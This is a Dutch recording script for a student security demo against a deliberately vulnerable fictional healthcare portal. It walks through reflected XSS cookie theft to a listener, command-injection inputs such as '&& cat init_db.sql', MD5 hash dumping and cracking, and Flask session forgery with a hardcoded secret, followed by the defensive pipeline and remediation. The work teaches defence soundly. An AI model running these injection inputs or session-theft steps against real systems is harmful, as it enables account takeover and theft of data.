# Opname-draaiboek — HealthBridge demo-video

Stap-voor-stap script voor de **video-opname** van de presentatie/demo (vereist als
downloadbare link bij de inlevering). Richtduur: **8–12 minuten**. Neem op met OBS Studio
of de ingebouwde schermopname; spreek rustig in en toon telkens wat je doet.

> Zorg dat de app draait vóór de opname: `cd app && docker compose up -d` (poort 8080).

---

## Voorbereiding (vóór de opname)

- [ ] App draait op http://localhost:8080 (of de Azure-URL)
- [ ] `pip install -r red-team/tools/requirements.txt`
- [ ] Twee browservensters: één normaal (aanvaller), één **incognito** (slachtoffer)
- [ ] Terminal open in `red-team/tools/`
- [ ] OWASP ZAP-rapport open (reflected XSS zichtbaar)
- [ ] GitHub Actions-run (rood) open; Sentinel Logs open (optioneel)
- [ ] Schermopname getest (beeld + geluid)

---

## Scène 1 — Intro & context (1 min)
- Toon de **publieke website** (home → over ons → team → contact).
- "HealthBridge is een fictief Belgisch zorgportaal in Azure. We tonen een volledige
  aanvalsketen én de verdediging ertegen. Ons scenario PHANTOM-MED is gebaseerd op de
  ALPHV/BlackCat-groep (Change Healthcare, 2024)."
- Log kort in als `admin` / `admin123`, toon het dashboard, log uit.

## Scène 2 — De scan (1 min)
- Toon het **ZAP-rapport**: *Cross Site Scripting (Reflected)* op `/login`.
- "DAST vond een reflected XSS op de loginpagina. Dat wordt ons toegangspunt. SQL
  Injection staat op PASS — die hebben we verholpen."

## Scène 3 — Session capture via XSS (2,5 min)
- Terminal: `python live_capture.py --url http://localhost:8080 --vector reflected`
- Kopieer de geprinte `/login?msg=...`-link naar het **incognitovenster**.
- Log daar in als `dr.peeters` / `Peeters!456`.
- Terug naar de terminal: toon **COOKIE OPGEVANGEN** en **SESSIE OVERGENOMEN**.
- "Op het moment van inloggen stuurt de payload de session-cookie naar ons — de cookie
  heeft geen HttpOnly. We zijn dr.peeters, zonder zijn wachtwoord. Dit is MITRE T1539."

## Scène 4 — Command injection → RCE → dump → crack (2,5 min)
- Terminal: `python cmd_exploit.py --url http://localhost:8080 --login admin:admin123 --crack wordlist.txt`
  _(of `--cookie <buitgemaakte_session>` uit scène 3)_
- Toon de gedumpte **users-tabel (MD5)** en daarna **7/7 gekraakt**.
- "De diagnosepagina plakt invoer in een shell — remote code execution. We dumpen de
  gebruikerstabel; de wachtwoorden zijn ongezouten MD5 en kraken in een fractie van een
  seconde. Gelijk aan hashcat -m 0."

## Scène 5 — (optioneel) Session forgery (30 sec)
- Terminal: `python session_demo.py --secret healthbridge2024 --user admin --url http://localhost:8080`
- "Met het hardcoded secret signeren we zelfs zónder diefstal een geldige admin-cookie."

## Scène 6 — Verdediging: pipeline & detectie (2 min)
- GitHub Actions: toon de **rode** security-pipeline (Gitleaks, Semgrep, Trivy, ZAP, Checkov).
- "Elke kwetsbaarheid wordt vóór deployment gevonden; de security gate blokkeert."
- Sentinel: toon KQL-regel **09 (web-app injection)** en een alert.
- IR-playbook: wijs de containment-stappen aan (sessies invalideren, secret roteren, patchen).

## Scène 7 — Remediatie & afsluiting (1 min)
- Toon het **remediatierapport** (voor/na pipeline-tabel).
- "Fixes: geen shell + allowlist, output-escaping + CSP, HttpOnly-cookies, secret in Key
  Vault, bcrypt met salt, least-privilege RBAC. Daarna gaat de pipeline groen."
- Sluit af met de kernboodschap: **diepteverdediging** — meerdere kleine fouten samen
  veroorzaken de breach; shift-left + detectie + respons breken de keten.

---

## Taakverdeling in de video
| Spreker | Scènes |
|---------|--------|
| Ilkay | 1–2 (context, scan, architectuur/CTI) |
| Burak | 3–5 (live aanvallen) |
| Ferre | 6–7 (pipeline, detectie, remediatie) |

> Tip: knip lange installs/wachttijden eruit in de montage; houd het tempo hoog.

---

# Cloud-demo (Azure) — volledige uitvoering

De app draait live op **https://healthbridge-lab-app.azurewebsites.net** (auto-deploy
vanaf `main`). Onderstaande keten is end-to-end getest tegen deze cloud-URL.

**Testaccounts** (wachtwoord opgeslagen als ongezouten MD5):
`admin/admin123` · `dr.peeters/Peeters!456` · `dr.vermeulen/Vermeulen#789` ·
`dr.laurent/Laurent@2024` · `nurse01/nurse2024` · `nurse02/Verpleg!23` · `receptie/balie2024`

## Stap 1 — Vulnerability scan op /login
```bash
docker run --rm -t ghcr.io/zaproxy/zaproxy:stable zap-baseline.py \
  -t https://healthbridge-lab-app.azurewebsites.net -r zap-azure.html
```
Toon in het rapport: **Cross Site Scripting (Reflected)** op de `msg`-parameter van
`/login`, plus *Cookie without HttpOnly flag*. Dit is ons toegangspunt.

## Stap 2 — MITM: session token capturen (zie "Cloud-demo met ngrok" hierboven)
Start ngrok + `live_capture.py`, open de geprepareerde `/login?msg=...`-link als
slachtoffer en log in. Resultaat:
```
[+] COOKIE OPGEVANGEN ... session = eyJ1c2VyIjoi... [+] SESSIE OVERGENOMEN
```
Kopieer de buitgemaakte `session`-waarde.

## Stap 3 — Inloggen met de gestolen session token
1. Open https://healthbridge-lab-app.azurewebsites.net in een schoon venster.
2. DevTools (F12) → **Application → Cookies** → selecteer de site.
3. Zet (of voeg toe) cookie **`session`** = de buitgemaakte waarde → **refresh**.
4. Je bent nu ingelogd als het slachtoffer — zonder wachtwoord. Ga naar
   **/dashboard** om te tonen als wie.

## Stap 4 — Command injection op /diagnostics
Ga naar **https://healthbridge-lab-app.azurewebsites.net/diagnostics** en vul in het
"Host"-veld achtereenvolgens in (de server draait `getent hosts <invoer>` in een shell):

| Invoer | Resultaat |
|--------|-----------|
| `&& ls` | lijst van alle bestanden (app.py, init_db.sql, local.db, templates, ...) |
| `&& cat app.py` | broncode — hierin: `app.secret_key = 'healthbridge2024'` (hardcoded secret, CWE-798) |
| `&& cat init_db.sql` | de `users`-tabel met **username + MD5-hash** van elk account |

> Dit is remote code execution (CWE-78): we voeren willekeurige commando's uit op de server.

## Stap 5 — Wachtwoorden dumpen en kraken (MD5)
Kopieer de 7 `username : hash`-regels uit `init_db.sql` naar een bestand
`users_dump.txt` (formaat `user:hash`), bijvoorbeeld:
```
admin:0192023a7bbd73250516f069df18b500
dr.peeters:c7458a2fd443feb6f0d66cdebd15412b
dr.vermeulen:ee66f262398905c3920a95b99a486734
dr.laurent:96ea83c16d69db9ba5a14eb2a8cd515e
nurse01:012c9996efc69485eb74147e6563ab6b
nurse02:99a22f1968e09b2257b4b7441ea01281
receptie:4eabd4c37d8aa2c5dcb4d9495bb20f7e
```
Kraak ze met de woordenlijst:
```bash
cd red-team/tools
python hash_cracker.py users_dump.txt wordlist.txt
```
Resultaat: **7/7 gekraakt** → alle usernames + wachtwoorden in klaartekst
(gelijkwaardig aan `hashcat -m 0 users_dump.txt wordlist.txt`).

## Alternatief — alles in één commando
In plaats van de handmatige stappen 4–5 kan het geautomatiseerd met de gestolen cookie:
```bash
python cmd_exploit.py --cookie <buitgemaakte_session> --crack wordlist.txt
```
Dit misbruikt dezelfde command injection, dumpt de users-tabel én kraakt de hashes.

## Krachtige variant — via het hardcoded secret (geen cookie/wachtwoord nodig)
In stap 4 vond je met `cat app.py` het secret `healthbridge2024`. Flask-sessies zijn
slechts HMAC-gesigneerde cookies, dus met dat secret **forge** je zelf een geldige
admin-sessie — zonder een slachtoffer, zonder een gestolen cookie en zonder wachtwoord:
```bash
cd red-team/tools
python cmd_exploit.py --forge-secret healthbridge2024 --crack wordlist.txt
```
Dit: (1) signeert een admin-cookie met het gelekte secret, (2) misbruikt de command
injection op `/diagnostics`, (3) dumpt de users-tabel en (4) kraakt alle MD5-hashes —
**7/7**. Dit toont de volle impact van CWE-798 (hardcoded credentials): het secret uit de
broncode = de sleutel tot elke sessie én, via de RCE, tot alle wachtwoorden.

Losse session forgery tonen (alleen de cookie):
```bash
python session_demo.py --secret healthbridge2024 --user admin --url https://healthbridge-lab-app.azurewebsites.net
```

## Stap 6 — Admin-overname: alle gebruikers beheren (/beheer)
Met de geforgede **admin**-sessie heb je nu volledige beheerrechten. Zet de geforgede
cookie in de browser (DevTools → Cookies → `session`) en ga naar
**https://healthbridge-lab-app.azurewebsites.net/beheer**.

- Je ziet **alle gebruikers** met hun rol.
- Je kunt elk **wachtwoord resetten** en elk **account verwijderen**.
- Ter contrast: een **gestolen doctor-sessie** (bv. dr.peeters) krijgt op `/beheer` een
  **403** — alleen de admin-rol mag beheren. Precies dáárom forge je het admin-account.

> Dit is de privilege-escalatie: van één gelekt secret naar volledige controle over alle
> accounts van het zorgportaal (MITRE **T1078** — Valid Accounts).

## Samenvatting van de keten (voor de slide)
`reflected XSS op /login` → `session token gestolen (MitM)` → `ingelogd zonder wachtwoord`
→ `command injection op /diagnostics (RCE)` → `secret + users-tabel gedumpt` →
`MD5-hashes gekraakt` → `admin-sessie geforged met secret` → `volledig gebruikersbeheer
(/beheer)` → **volledige compromittering**.
